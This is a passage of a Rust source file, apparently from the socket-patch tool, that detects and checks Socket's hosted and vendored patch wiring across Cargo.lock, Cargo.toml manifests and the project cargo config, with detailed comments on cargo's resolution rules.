//! Cargo — `Cargo.lock`, `Cargo.toml`, and the project cargo config
//! (`.cargo/config`, which cargo reads IN PREFERENCE to `.cargo/config.toml`
//! when both exist, else `.cargo/config.toml`).
//!
//! ## Hosted (`scan --mode hosted`, `patch::redirect::rewrite_cargo`)
//!
//! The rewriter edits three files together or not at all (it skips a dep
//! entirely when any of them cannot be edited):
//!
//! * `Cargo.toml`: EVERY declaration of the crate (rename-aware, every
//!   dependency table incl. `[target.*]` and `[workspace.dependencies]`)
//!   gains `registry = "socket-patch-<uuid>"` — inline
//!   `{ version = "…", registry = "…" }` or a `registry = "…"` line in the
//!   `[dependencies.<key>]` table form;
//! * `Cargo.lock`: the crate's `[[package]]` gets
//!   `source = "sparse+<index>"` and `checksum = "<sha256 hex of the patched
//!   .crate>"`, where `<index>` is
//!   `https://patch.socket.dev/patch-registry/cargo/<token>/<uuid>/index/`;
//! * the cargo config: the registry DEFINITION
//!   `[registries.socket-patch-<uuid>] index = "sparse+<index>"`.
//!
//! A ref comes from the `Cargo.lock` entry — the resolved identity (exact
//! version, content pin): the source must name a Socket patch server
//! ([`DiscoverCtx::hosted_uuid`]; `sparse+` / `registry+` kinds only), and
//! the uuid is the index's last canonical-uuid segment (the grant token
//! before it may be uuid-shaped). The rewriter always writes the checksum
//! (it skips a dep with no / malformed cksum), so `integrity_required` is
//! set; the checksum becomes [`LockIntegrity::Sha256Hex`]. A v1 lock
//! (cargo < 1.41) files it in `[metadata]` as `"checksum <name> <version>
//! (<source>)"` instead — read as the same pin.
//!
//! The manifests decide whether cargo still USES that entry (rule 10): cargo
//! re-resolves a locked package whose source no longer matches the
//! manifest's declaration. The manifests are the root `Cargo.toml` and every
//! workspace member's (`<dir>/Cargo.toml`, enumerated as the hosted rewriter
//! enumerates the manifests it pins:
//! [`crate::utils::cargo_workspace::member_manifests_in`], minus `.socket/`
//! and `target/`), whose declarations count alike. So for the lock entry's
//! crate:
//!
//! * not declared in any of them and routed by no `[patch]` registry pin
//!   (only registry dependents declare the crate), or no / unparseable root
//!   manifest → withheld ([`unrouted`]: [`DIAG_REF_UNATTRIBUTABLE`], the
//!   entry kept only as a pin the management commands unwind,
//!   [`Discovery::shadowed`]): a dependency resolves from the source its
//!   declaration names, so cargo takes the crate from crates.io and
//!   rewrites the lock (or fails under `--locked`). No Socket writer
//!   produces that state (the rewriter pins a declaration or skips the
//!   crate);
//! * some declaration names `socket-patch-<uuid>` (the same uuid) → ref,
//!   when a declaration cargo honors routes this version to the patch
//!   ([`Decl::routes`]: a live dependency pinned to it whose requirement
//!   may select the version, or a `[patch]` registry pin cargo does not
//!   ignore). The other declarations that may select the locked version
//!   then decide whether it is attested ([`beside_the_pin`]: one pinned to
//!   ANOTHER patch adds its conflict ref, one cargo builds its own copy
//!   for marks the ref
//!   [`super::UnattestedKind::CargoUnpinnedDeclaration`]); a ref those
//!   withhold stands even when nothing routes it. A
//!   `[workspace.dependencies]` template counts only when a manifest
//!   inherits it. A name that sits only where cargo does not act on it (a
//!   `[patch]` entry cargo ignores, a template nothing inherits, a pin for
//!   another version) with nothing else to withhold the ref → withheld the
//!   same way ([`unrouted`]);
//! * declarations pin only OTHER `socket-patch-<V>` registries → the lock
//!   ref AND a `Cargo.toml` ref for `<V>` at the locked version (no pin):
//!   the files disagree and the CLI gates the package as `wiring_conflict`;
//! * declared, but no declaration pins a Socket registry (the pin was
//!   reverted, or moved to a user registry) → no ref, [`DIAG_REF_INVALID`]:
//!   cargo resolves the declared source, never the stale lock entry.
//!
//! `[patch.<source>]` entries carrying `registry = "socket-patch-<uuid>"`
//! (a hand-wired variant cargo honors), in the root manifest or the
//! effective project config, count as declarations too. The
//! project config's `[registries.socket-patch-<uuid>]` definition, when
//! present, must index the same patch (project config overrides
//! `$CARGO_HOME`, so a disagreeing definition is what cargo resolves
//! against → [`DIAG_REF_INVALID`], no ref); a missing definition proves
//! nothing (it may live in `$CARGO_HOME/config.toml`). A definition is never
//! a ref by itself, nor is a `Cargo.toml` pin with no Socket-sourced lock
//! entry (no exact version, or a lock that routes the crate elsewhere) →
//! [`DIAG_REF_UNATTRIBUTABLE`].
//!
//! ## Vendored (`vendor`, `vendor::cargo` + `vendor::cargo_manifest`)
//!
//! `Cargo.lock` is the PRIMARY identity signal: the detached entry loses
//! `source` + `checksum` and its version is the copy's TAGGED version
//! `<version>+socket.<uuid>` (`vendor::cargo_lock::detach_lock_entry`,
//! `vendor::cargo_tag`) — what cargo locks for the tagged copy it builds.
//! The purl version is the tag stripped (`pkg:cargo/<name>@<version>`), and
//! the tag's uuid must be the uuid of the wiring's copy path: a sourceless
//! entry tagged for ANOTHER uuid means the copy cargo builds is not the one
//! this wiring names (a config override elsewhere, or a stale `[patch]`) →
//! no ref ([`DIAG_REF_INVALID`]). A tagged entry that no visible wiring
//! names (the `[patch]` lives in a config discovery does not read, or was
//! removed) is [`DIAG_REF_UNATTRIBUTABLE`]. The entry tagged for the path
//! uuid decides whenever one exists (a same-version untagged sibling — the
//! user's own path fork, which cargo locks beside the tagged copy — does
//! not matter); failing that, a tagged sibling for another uuid rejects it.
//! An UNTAGGED sourceless entry alone is a copy vendored before tagged
//! versions and counts only while the copy's own `Cargo.toml` is untagged
//! too: cargo locks a tagged copy at its tagged version, so beside a tagged
//! copy an untagged entry is some OTHER crate cargo built (a `[patch]`
//! override in a config discovery does not read, a path dependency) → no
//! ref ([`DIAG_REF_INVALID`]). A copy whose `Cargo.toml` is tagged for
//! another uuid than its path is no ref either. The wiring is a
//! `[patch.crates-io]` path entry
//! `<key> = { path = ".socket/vendor/cargo/<uuid>/<name>-<version>" }` —
//! PRIMARILY in the root `Cargo.toml` (what v5+ `vendor` writes; `<key>` is
//! the Socket-owned `<name>-socket-<uuid8>` with `package = "<name>"`),
//! and for projects vendored by an older release in the effective project
//! config (pre-v5 wiring; cargo honors both). Matching is KEY-AGNOSTIC:
//! the entry's crate is `package = "…"` when renamed, else the key, and any
//! `[patch.<source>]` table counts (inline, sub-table, or
//! `[patch] crates-io = { … }` forms). The path must be root-anchored
//! ([`vendor_ref`]: a `../` or absolute spelling consumes some OTHER
//! checkout's copy), the leaf (optionally under `.pnpm/`) a single `<name>-<version>` directory for the
//! entry's crate. The lock is the liveness truth source (the prune GC's
//! in-use verdict, `Discovery::vendor_entry_in_use`, reads it from these
//! refs): when a `Cargo.lock` parses, it
//! must hold a SOURCELESS `[[package]]` for that name + version — an entry
//! with a registry source (re-resolved, or a hosted takeover) or none at
//! all means the copy is not what builds, and so does a
//! `[[patch.unused]]` entry for that name + version (cargo's own record of
//! a `[patch]` left out of the graph — e.g. by the user's path dependency,
//! whose lock entry is sourceless too), so no ref ([`DIAG_REF_INVALID`]).
//! No lock (first build pending) or an unparseable one (cargo refuses to
//! build) keeps the ref. A manifest entry
//! cargo ignores is no ref ([`DIAG_REF_INVALID`]) either: cargo lets a
//! project-config `[patch]` item with the same key replace it (unless that
//! item wires the same path — the half-migrated shape, attested through the
//! config), and a `[patch."<crates.io URL>"]` table in the manifest
//! replaces `[patch.crates-io]` wholesale — both leave the lock looking
//! exactly like live Socket wiring.
//! A ref whose build may also compile a copy of the version the wiring does
//! not reach (a `[patch.<source>]` entry replaces the crate only in
//! declarations from `<source>`) stays a ref but is marked
//! [`super::UnattestedKind::CargoPatchBypassed`] ([`patch_bypassed`]).
//! A `.socket/cargo-patches/` path (the retired redirect backend) carries no
//! uuid and is not a ref. Socket-shaped entries in a `.cargo/config.toml`
//! that cargo ignores (because `.cargo/config` exists) are diagnosed, never
//! read.

use std::collections::{BTreeMap, BTreeSet};

use toml_edit::{DocumentMut, Item, TableLike};

use super::{
    names_vendor_dir, simple_purl, socket_patch_name_uuid, toml_or_diag, vendor_ref, DiscoverCtx,
    Discovery, PatchedRef, TomlDiag, UnattestedKind, UnlockedPin, VendorRef, DIAG_REF_INVALID,
    DIAG_REF_UNATTRIBUTABLE,
};
use crate::formats::cargo::{
    is_crates_io_patch_table, is_crates_io_source, is_registry_source, CargoLock, CopyClaim,
    LockedPackage,
};
use crate::patch::redirect::generation::{hosted_pin_name, PIN_NAME_PREFIX};
use crate::patch::redirect::{cargo_req_selects, CargoReqMatch};
use crate::utils::digest::is_hex64_lower;
use crate::utils::purl_key::canonical_base_purl;
use crate::vendor::cargo_config::{
    effective_config_rel_in, patch_entries, registry_definitions, CONFIG_LEGACY, CONFIG_TOML,
};
use crate::vendor::cargo_manifest::{crates_io_url_alias_tables, is_crates_io_url_alias};
use crate::vendor::cargo_tag;
use crate::vendor::lock_inventory::LockIntegrity;
use crate::vendor::path::cargo_copy_leaf;

const CARGO_LOCK: &str = "Cargo.lock";
const CARGO_TOML: &str = "Cargo.toml";

/// Manifest dependency-table names (cargo still accepts the deprecated
/// underscore spellings).
const DEP_TABLES: [&str; 5] = [
    "dependencies",
    "dev-dependencies",
    "build-dependencies",
    "dev_dependencies",
    "build_dependencies",
];

pub(crate) async fn extract(ctx: &DiscoverCtx<'_>, out: &mut Discovery) {
    let root = read_toml(ctx, CARGO_TOML, out).await;
    let member = match &root {
        Some(doc) => workspace_member(ctx, doc).await,
        None => None,
    };
    let Some(detail) = member else {
        return extract_root(ctx, root, out).await;
    };
    // A workspace member: nothing in it is wiring. It is read as a root
    // only to know what it holds: each hosted pin stays among the pins the
    // management commands unwind ([`Discovery::shadowed`]), and nothing
    // else of that reading is kept.
    let mut as_root = Discovery::default();
    extract_root(ctx, root, &mut as_root).await;
    for r in as_root.refs.into_iter().chain(as_root.shadowed) {
        if r.mode == super::WiringMode::Hosted {
            out.shadow(r);
        }
    }
    for rel in [CARGO_TOML, CARGO_LOCK, CONFIG_TOML, CONFIG_LEGACY] {
        let Ok(bytes) = ctx.view.read_bytes(rel).await else {
            continue;
        };
        ctx.recognize_ignored(rel).await;
        let text = String::from_utf8_lossy(&bytes);
        if text.contains(PIN_NAME_PREFIX)
            || !super::socket_identities(&text, &ctx.origin).is_empty()
        {
            out.diag(DIAG_REF_UNATTRIBUTABLE, rel, format!("{rel}: {detail}"));
        }
    }
}

/// [`extract`] for a project directory that is the workspace root cargo
/// builds from, `root` being its parsed manifest.
async fn extract_root(ctx: &DiscoverCtx<'_>, root: Option<DocumentMut>, out: &mut Discovery) {
    let lock = load_lock(ctx, out).await;
    let config = read_config(ctx, out).await;
    // Every `[patch]` entry pointing at a Socket copy, the root manifest's
    // (with why cargo ignores it, if it does) and then the config's.
    let mut wired_all: Vec<(WiredCopy, Option<String>)> = Vec::new();
    let mut shadow: Option<Shadow> = None;
    if let Some(doc) = &root {
        let s = Shadow::new(doc, config.as_ref());
        wired_all.extend(socket_copies(doc).into_iter().map(|w| {
            let why = s.why(&w.table, &w.key, Some(&w.path), None);
            (w, why)
        }));
        shadow = Some(s);
    }
    if let Some((_, doc)) = &config {
        wired_all.extend(socket_copies(doc).into_iter().map(|w| (w, None)));
    }
    // The root manifest, then every workspace member's — the manifests the
    // hosted rewriter pins a crate in (each that declares it).
    let mut manifests: Vec<(String, DocumentMut)> = Vec::new();
    if let Some(doc) = root {
        // Any Socket pin the root or the config carries, a `[patch]`
        // entry included: members may hold the declarations it governs.
        let root_pins = doc.to_string().contains(PIN_NAME_PREFIX)
            || config
                .as_ref()
                .is_some_and(|c| c.1.to_string().contains(PIN_NAME_PREFIX));
        // A vendored copy wired in the root or the config is weighed against
        // every member's declarations ([`patch_bypassed`]).
        let vendored = !wired_all.is_empty();
        manifests.push((CARGO_TOML.to_string(), doc));
        manifests.extend(read_members(ctx, &lock, root_pins, vendored, out).await);
    }
    let manifest: Option<&DocumentMut> = manifests.first().map(|(_, doc)| doc);

    // Crate name → each declaration of it in the root or a member manifest
    // (its file, `registry` value — `None` = declared with no registry key —
    // and version requirement). Absent map = no usable root manifest.
    let decls = manifest.map(|doc| {
        let mut decls = manifest_declarations(&manifests);
        // `[patch]` is read from the root manifest only: cargo ignores (and
        // warns about) a member's.
        for patch in patch_entries(doc) {
            if let Some(reg) = patch.registry {
                let name = patch.name.to_string();
                // An entry cargo ignores (a crates.io URL table replaces
                // `[patch.crates-io]`; the config redefines the key) is
                // Socket's wiring still (the ref stays) but pins nothing.
                let mut decl = Decl::patch(CARGO_TOML, patch.source, reg);
                decl.live = shadow
                    .as_ref()
                    .is_none_or(|s| s.why(patch.source, patch.key, None, Some(reg)).is_none());
                decls.entry(name).or_default().push(decl);
            }
        }
        // The config's `[patch]` registry pins are also declarations cargo
        // honors, for a crate only registry dependents declare too.
        if let Some((file, doc)) = &config {
            for patch in patch_entries(doc) {
                if let Some(reg) = patch.registry {
                    decls
                        .entry(patch.name.to_string())
                        .or_default()
                        .push(Decl::patch(file, patch.source, reg));
                }
            }
        }
        decls
    });
    let definitions: BTreeMap<String, String> = config
        .as_ref()
        .map(|(_, doc)| registry_definitions(doc).into_iter().collect())
        .unwrap_or_default();

    hosted_from_lock(ctx, &lock, &manifests, decls.as_ref(), &definitions, out);
    unpatched_twins(ctx, &lock, out);
    if let Some(decls) = &decls {
        unresolved_manifest_pins(ctx, &lock, decls, &definitions, out);
    }
    // Only the entries cargo honors redirect declarations to a copy: a
    // shadowed manifest entry covers nothing (cargo builds whatever replaced
    // it).
    let wired: Vec<WiredCopy> = wired_all
        .iter()
        .filter(|(_, why)| why.is_none())
        .map(|(w, _)| w.clone())
        .collect();
    let bypass = Bypass {
        lock: &lock,
        decls: decls.as_ref(),
        wired: &wired,
        registries: &config_registries(config.as_ref()),
    };
    if let Some(doc) = manifest {
        vendored_from_patches(ctx, CARGO_TOML, doc, shadow.as_ref(), &bypass, out).await;
    }
    if let Some((file, doc)) = &config {
        vendored_from_patches(ctx, file, doc, None, &bypass, out).await;
    }
    let copies: Vec<VendorRef> = wired_all.into_iter().map(|(w, _)| w.vref).collect();
    unattributed_tags(&lock, &copies, out);
}

/// How the workspace-root check's detail ends for discovery.
const MEMBER_HINT: &str = "cargo reads `[patch]` and Cargo.lock only at the workspace root, so \
                           the Socket patch references here are not attested; run socket-patch \
                           from the workspace root (the directory holding its Cargo.toml and \
                           Cargo.lock)";

/// Why the project directory is not the workspace root cargo builds from,
/// when it is not ([`crate::vendor::cargo::workspace_root_refusal`], the
/// check both writers refuse a project by): a workspace member, whose
/// `[patch]` cargo ignores and whose own `Cargo.lock` cargo never reads
/// (the workspace root's decides what builds). Nothing in it is wiring
/// ([`extract`]): its Socket identities are still recognized (rule 11), so
/// a ledger claim they alone mention is dead, and each file carrying one is
/// diagnosed with this detail (which also keeps a vendored artifact from
/// the prune GC). Disk runs only: an in-memory project has no ancestors.
async fn workspace_member(ctx: &DiscoverCtx<'_>, manifest: &DocumentMut) -> Option<String> {
    // Of the project's files the check reads only the manifest; the rest
    // are its ancestors', which no overlay of the project's files changes.
    let dir = ctx.disk_root_reading([CARGO_TOML])?;
    crate::vendor::cargo::workspace_root_refusal(dir, manifest, MEMBER_HINT).await
}

/// Diagnose Socket-tagged sourceless lock entries that no visible
/// `[patch]` wiring names (`.socket/vendor/cargo/<uuid>/<name>-<version>`):
/// the lock records a vendored copy the files discovery reads cannot
/// attribute, so it is not attested.
fn unattributed_tags(lock: &Lock, wired: &[VendorRef], out: &mut Discovery) {
    for pkg in lock.packages() {
        if pkg.source.is_some() {
            continue;
        }
        let Some((version, uuid)) = cargo_tag::split_tag(&pkg.version) else {
            continue;
        };
        let leaf = format!("{}-{version}", pkg.name);
        if wired
            .iter()
            .any(|v| v.uuid == uuid && cargo_copy_leaf(&v.leaf) == Some(&leaf))
        {
            continue;
        }
        out.diag(
            DIAG_REF_UNATTRIBUTABLE,
            CARGO_LOCK,
            format!(
                "{CARGO_LOCK}: {} {} is a Socket-vendored copy (patch {uuid}), but no \
                 [patch] entry in {CARGO_TOML} or the project cargo config points at \
                 .socket/vendor/cargo/{uuid}/{leaf}; not counted",
                pkg.name, pkg.version
            ),
        );
    }
}

// ── reads ────────────────────────────────────────────────────────────────

/// The state of the root `Cargo.lock`, read through the format's model
/// ([`CargoLock`]).
#[derive(Debug)]
enum Lock {
    /// No lock (or unreadable — diagnosed by the read).
    Absent,
    /// Present but not TOML (diagnosed).
    Unparseable,
    Parsed(CargoLock),
}

impl Lock {
    fn packages(&self) -> &[LockedPackage] {
        match self {
            Lock::Parsed(lock) => lock.packages(),
            Lock::Absent | Lock::Unparseable => &[],
        }
    }
}

async fn load_lock(ctx: &DiscoverCtx<'_>, out: &mut Discovery) -> Lock {
    let Some(text) = ctx.read_text(CARGO_LOCK, out).await else {
        return Lock::Absent;
    };
    let Some(doc) = parse_toml(CARGO_LOCK, &text, out) else {
        return Lock::Unparseable;
    };
    // v1–v4 all list packages as `[[package]]` (a v1 lock's `[metadata]`
    // checksums read as the same pin the inline v2+ `checksum` is — the
    // hosted rewriter writes it there for a v1 lock); `[[patch.unused]]` is
    // never a package — it is the "not wired" shape, kept apart.
    Lock::Parsed(CargoLock::from_doc(&doc))
}

/// Guarded read + parse of a TOML file (`None`: missing, unreadable, or
/// unparseable — the latter two diagnosed).
async fn read_toml(ctx: &DiscoverCtx<'_>, file: &str, out: &mut Discovery) -> Option<DocumentMut> {
    let text = ctx.read_text(file, out).await?;
    parse_toml(file, &text, out)
}

/// Every workspace member manifest (`<dir>/Cargo.toml`) of the root one,
/// parsed — the set the hosted rewriter pins in
/// ([`crate::utils::cargo_workspace::member_manifests_in`], keeping the
/// keys it accepts: never under `.socket/` — a vendored copy is Socket's,
/// not a declaration — or a build `target/`). Unparseable ones are skipped
/// (diagnosed).
///
/// Members only ever decide about Socket wiring, so they are parsed only
/// when there is some they could decide about: a lock with a
/// Socket-sourced package, or a `socket-patch-` name in a member's own
/// text, the root's or the config's (a pin to diagnose or recognize, a
/// `[patch]` entry members declare, a lockless pin, [`UnlockedPin`]),
/// whatever the lock says (stale, unparseable or absent). `vendored` (the
/// root manifest or the config wires a Socket copy through `[patch]`,
/// whose lock entries are sourceless) always reads them: a member's
/// declaration from a source the `[patch]` does not redirect bypasses the
/// copy ([`patch_bypassed`]).
async fn read_members(
    ctx: &DiscoverCtx<'_>,
    lock: &Lock,
    root_pins: bool,
    vendored: bool,
    out: &mut Discovery,
) -> Vec<(String, DocumentMut)> {
    let socket_sourced =
        vendored || (matches!(lock, Lock::Parsed(_)) && has_socket_sourced(ctx, lock));
    let texts: Vec<(String, String)> =
        crate::utils::cargo_workspace::member_manifest_texts_in(&ctx.view)
            .await
            .into_iter()
            .filter(|(rel, _)| crate::patch::redirect::is_cargo_member_manifest_key(rel))
            .collect();
    if !socket_sourced && !root_pins && !texts.iter().any(|(_, t)| t.contains(PIN_NAME_PREFIX)) {
        return Vec::new();
    }
    let mut members = Vec::new();
    for (rel, text) in texts {
        ctx.adopt_read(&rel, &text);
        if let Some(doc) = parse_toml(&rel, &text, out) {
            members.push((rel, doc));
        }
    }
    members
}

/// Whether the lock resolves some package from a Socket patch server.
fn has_socket_sourced(ctx: &DiscoverCtx<'_>, lock: &Lock) -> bool {
    lock.packages().iter().any(|p| {
        p.source
            .as_deref()
            .is_some_and(|s| source_uuid(ctx, s).is_some())
    })
}

fn parse_toml(file: &str, text: &str, out: &mut Discovery) -> Option<DocumentMut> {
    toml_or_diag(file, text, TomlDiag::TrimEnd, out).map(toml_edit::Document::into_mut)
}

/// The config file cargo actually reads ([`effective_config_rel_in`]), parsed,
/// with its root-relative name. When `.cargo/config` exists cargo ignores
/// `.cargo/config.toml` entirely (and warns); Socket-shaped wiring left in
/// the ignored file is diagnosed so a "why is my patch not attested" has an
/// answer.
async fn read_config(
    ctx: &DiscoverCtx<'_>,
    out: &mut Discovery,
) -> Option<(&'static str, DocumentMut)> {
    if effective_config_rel_in(ctx.view).await == CONFIG_TOML {
        return read_toml(ctx, CONFIG_TOML, out)
            .await
            .map(|doc| (CONFIG_TOML, doc));
    }
    // Reading the ignored file only to explain it: its parse errors are not
    // cargo's problem, so it is parsed quietly.
    let mut scratch = Discovery::default();
    if let Some(ignored) = read_toml(ctx, CONFIG_TOML, &mut scratch).await {
        let socket_shaped = patch_entries(&ignored)
            .iter()
            .any(|p| p.path.is_some_and(names_vendor_dir))
            || !registry_definitions(&ignored).is_empty();
        if socket_shaped {
            out.diag(
                DIAG_REF_INVALID,
                CONFIG_TOML,
                format!(
                    "{CONFIG_TOML}: its Socket patch wiring is ignored — cargo reads \
                     {CONFIG_LEGACY} instead when both exist"
                ),
            );
        }
    }
    read_toml(ctx, CONFIG_LEGACY, out)
        .await
        .map(|doc| (CONFIG_LEGACY, doc))
}

// ── manifest / config shapes ─────────────────────────────────────────────

/// Where cargo takes one declaration of a crate from.
#[derive(Debug, Clone, PartialEq, Eq)]
enum DeclSource {
    /// A `[patch.<table>]` entry's `registry` pin: it declares no
    /// dependency, but redirects the declarations cargo resolves from
    /// `<table>` ([`Decl::patched_by`]).
    Patch(String),
    /// A registry dependency: its `registry`, else crates.io.
    Registry,
    /// `registry-index = "<url>"`.
    RegistryIndex(String),
    /// `path = "…"` (cargo builds it locally, whatever `registry` says).
    Path,
    /// `git = "<url>"` (empty when the value is not a string).
    Git(String),
}

impl DeclSource {
    /// [`Decl::patched_by`] for a declaration from this source with `registry`
    /// (`None` = no registry key).
    fn patched_by(&self, registry: Option<&str>, table: &str) -> bool {
        match self {
            DeclSource::Registry => match registry.map(str::trim) {
                None | Some("crates-io") => is_crates_io_patch_table(table),
                Some(reg) => reg == table,
            },
            DeclSource::RegistryIndex(url) => {
                (is_crates_io_url_alias(url) && is_crates_io_patch_table(table))
                    || patch_source_key(url) == patch_source_key(table)
            }
            DeclSource::Git(url) => git_key(url).is_some_and(|k| git_key(table) == Some(k)),
            DeclSource::Path | DeclSource::Patch(_) => false,
        }
    }

    /// The source a `Cargo.lock` `source` names, as far as a `[patch]` table
    /// can redirect it: crates.io, another registry's index (a `sparse+`
    /// index keeps its prefix: it is another source than the git index at
    /// that URL), or a git repository (its `?query` / `#rev` cut). `None`
    /// for anything else.
    fn of_lock_source(source: &str) -> Option<DeclSource> {
        if is_crates_io_source(source) {
            return Some(DeclSource::Registry);
        }
        let source = source.trim();
        if let Some(index) = source.strip_prefix("registry+") {
            return Some(DeclSource::RegistryIndex(index.to_string()));
        }
        if source.starts_with("sparse+") {
            return Some(DeclSource::RegistryIndex(source.to_string()));
        }
        let repo = source.strip_prefix("git+")?;
        Some(DeclSource::Git(
            repo.split(['?', '#']).next().unwrap_or(repo).to_string(),
        ))
    }
}

/// One declaration of a crate: the root-relative file holding it, its
/// `registry` value (`None` = no registry key), its version requirement
/// and where cargo takes it from.
#[derive(Debug, Clone)]
struct Decl {
    file: String,
    registry: Option<String>,
    /// The `version` requirement (`None` for a `[patch]` registry pin, or
    /// a declaration without one).
    version: Option<String>,
    source: DeclSource,
    /// `false` for a `[workspace.dependencies]` template no manifest
    /// inherits (`workspace = true`): cargo resolves it for nobody.
    live: bool,
}

impl Decl {
    /// A `[patch.<table>]` entry's registry pin.
    fn patch(file: &str, table: &str, registry: &str) -> Self {
        Decl {
            file: file.to_string(),
            registry: Some(registry.to_string()),
            version: None,
            source: DeclSource::Patch(table.to_string()),
            live: true,
        }
    }

    /// The Socket patch uuid a well-formed `socket-patch-<uuid>` registry
    /// names.
    fn socket_uuid(&self) -> Option<String> {
        socket_patch_name_uuid(self.registry.as_deref()?, false)
    }

    /// Whether the registry is `socket-patch-…`-shaped (well-formed or not).
    fn socket_shaped(&self) -> bool {
        self.registry
            .as_deref()
            .is_some_and(|r| r.trim().starts_with(PIN_NAME_PREFIX))
    }

    /// The Socket patch this declaration itself pins the crate to: a
    /// `socket-patch-<uuid>` registry on a registry dependency or a
    /// `[patch]` entry. Beside `path`, `git` or `registry-index` the
    /// registry key does not decide where cargo takes the crate from (the
    /// hosted rewriter's own pinned check), so that is no pin.
    fn pin(&self) -> Option<String> {
        match self.source {
            DeclSource::Registry | DeclSource::Patch(_) => self.socket_uuid(),
            _ => None,
        }
    }

    /// Whether cargo routes `version` of the crate to Socket patch `uuid`
    /// through this declaration: a live dependency pinned to the patch
    /// ([`Decl::pin`]) whose requirement may select `version`, or a
    /// `[patch]` entry's pin that cargo honors.
    fn routes(&self, uuid: &str, version: &str) -> bool {
        self.live
            && self.pin().as_deref() == Some(uuid)
            && (matches!(self.source, DeclSource::Patch(_))
                || cargo_req_selects(self.version.as_deref(), version, &[])
                    != CargoReqMatch::NotOurs)
    }

    /// Whether the `[patch.<table>]` table redirects this declaration:
    ///
    /// * a registry dependency of that registry (`crates-io`, or a
    ///   crates.io URL alias, for one with no `registry` or
    ///   `registry = "crates-io"`, which cargo reads as crates.io too);
    /// * a `registry-index` dependency of that index URL
    ///   ([`patch_source_key`], the spelling `[patch]` tables compare in);
    ///   one naming the crates.io git index is crates.io itself (the same
    ///   cargo source), so `[patch.crates-io]` redirects it too;
    /// * a git dependency of that repository ([`git_key`], cargo's
    ///   canonical spelling).
    ///
    /// Any other difference reads as another source: at worst a missed
    /// redirect, so a withheld statement, never a false one.
    fn patched_by(&self, table: &str) -> bool {
        self.source.patched_by(self.registry.as_deref(), table)
    }

    /// "`<file>` declares `<name>` `<requirement>` from `<source>`", for
    /// messages. A `path` / `git` / `registry-index` overrides a Socket
    /// registry named beside it: that is said too, or the message reads as if
    /// the registry were missing.
    fn describe(&self, name: &str) -> String {
        let req = self
            .version
            .as_deref()
            .map_or_else(|| "with no version".to_string(), |v| format!("{v:?}"));
        let beside = match self.registry.as_deref() {
            Some(reg)
                if reg.starts_with(PIN_NAME_PREFIX) && self.source != DeclSource::Registry =>
            {
                format!(", which overrides its registry = \"{reg}\"")
            }
            _ => String::new(),
        };
        format!(
            "{} declares {name} {req} from {}{beside}",
            self.file,
            self.origin()
        )
    }

    /// Where cargo takes this dependency from, for messages.
    fn origin(&self) -> String {
        match (&self.source, self.registry.as_deref()) {
            (DeclSource::Git(_), _) => "a git repository".to_string(),
            (DeclSource::Path, _) => "a local path".to_string(),
            (DeclSource::RegistryIndex(url), _) => format!("the registry index {url}"),
            (_, Some(reg)) => format!("registry `{reg}`"),
            (_, None) => "crates.io".to_string(),
        }
    }
}

/// `url` with its scheme and host lowercased (both are case-insensitive),
/// trimmed, or `None` when empty.
fn lower_host(url: &str) -> Option<String> {
    let url = url.trim();
    if url.is_empty() {
        return None;
    }
    let host_end = url.find("://").map(|s| s + 3).map_or(0, |start| {
        start + url[start..].find('/').unwrap_or(url.len() - start)
    });
    Some(format!(
        "{}{}",
        url[..host_end].to_ascii_lowercase(),
        &url[host_end..]
    ))
}

/// A git repository URL as cargo's `CanonicalUrl` spells it: one trailing
/// `/` dropped, a GitHub URL lowercased whole (GitHub paths are
/// case-insensitive), a trailing `.git` dropped. `None` when empty.
fn git_key(url: &str) -> Option<String> {
    let mut url = lower_host(url)?;
    if url.ends_with('/') {
        url.pop();
    }
    let github = url
        .split_once("://")
        .is_some_and(|(_, rest)| rest.split('/').next() == Some("github.com"));
    if github {
        url = url.to_ascii_lowercase();
    }
    if let Some(stripped) = url.strip_suffix(".git") {
        url = stripped.to_string();
    }
    Some(url)
}

/// How a remedy names the lock entry of `name` `version` from `source` to
/// `cargo update -p` and `cargo tree -i`, as the argument to print.
///
/// The lock holds the vendored copy at `<version>+socket.<uuid>` too, and
/// cargo leaves build metadata out when it matches a spec, so `name` and
/// `name@version` both fit two packages and cargo refuses them as
/// ambiguous. The source tells them apart: the index or repository URL as
/// cargo compares it, without the `registry+` / `git+` kind (older cargos
/// do not read one) and without a git entry's `?reference` and `#commit`
/// (so two references of one repository still share a spec). A sparse
/// index keeps its `sparse+`, which is part of its URL.
///
/// The source is whatever the lock says, and the remedy is a line a user
/// pastes into a shell. It is printed, quoted, only when every character
/// of it is one no shell reads inside double quotes. Any other source
/// gets the bare name: cargo answers that with the specs it accepts.
fn lock_entry_spec(source: &str, name: &str, version: &str) -> String {
    let source = source.trim();
    let url = if let Some(index) = source.strip_prefix("registry+") {
        index
    } else if let Some(repo) = source.strip_prefix("git+") {
        repo.split(['?', '#']).next().unwrap_or(repo)
    } else {
        source
    };
    let plain = |text: &str| {
        !text.is_empty()
            && text
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || "-._~:/+@%=,".contains(c))
    };
    match (plain(name) && plain(version), plain(url)) {
        (true, true) => format!("\"{url}#{name}@{version}\""),
        (true, false) => name.to_string(),
        // A name or version no crate has: nothing of it goes on a command
        // line.
        (false, _) => "<crate>".to_string(),
    }
}

/// The source of a lock entry of `name` at exactly `version` that is not a
/// Socket patch server's: a copy cargo builds from crates.io, another
/// registry or git beside the patched one.
fn same_version_foreign_entry<'l>(
    ctx: &DiscoverCtx<'_>,
    lock: &'l Lock,
    name: &str,
    version: &str,
) -> Option<&'l str> {
    lock.packages()
        .iter()
        .filter(|p| p.name == name && p.version == version)
        .find_map(|p| {
            p.source
                .as_deref()
                .filter(|s| source_uuid(ctx, s).is_none())
        })
}

/// Crate name → its declarations ([`Decl`]).
type Decls = BTreeMap<String, Vec<Decl>>;

/// Every dependency declaration in `manifests` (root first, then members),
/// keyed by the crate it names (`package = "…"` when renamed, else the
/// key). `workspace = true` inheritors are not declarations of their own —
/// the root's `[workspace.dependencies]` template they inherit is, and it
/// is live only when some manifest inherits its key.
fn manifest_declarations(manifests: &[(String, DocumentMut)]) -> Decls {
    let entries: Vec<(&str, DepEntry)> = manifests
        .iter()
        .flat_map(|(file, doc)| {
            dependency_entries(doc)
                .into_iter()
                .map(move |d| (file.as_str(), d))
        })
        .collect();
    let inherited: BTreeSet<&str> = entries
        .iter()
        .filter(|(_, d)| d.inherits)
        .map(|(_, d)| d.key.as_str())
        .collect();
    let mut decls = Decls::new();
    for (file, dep) in entries.iter().filter(|(_, d)| !d.inherits) {
        let decl = Decl {
            file: file.to_string(),
            registry: dep.registry.clone(),
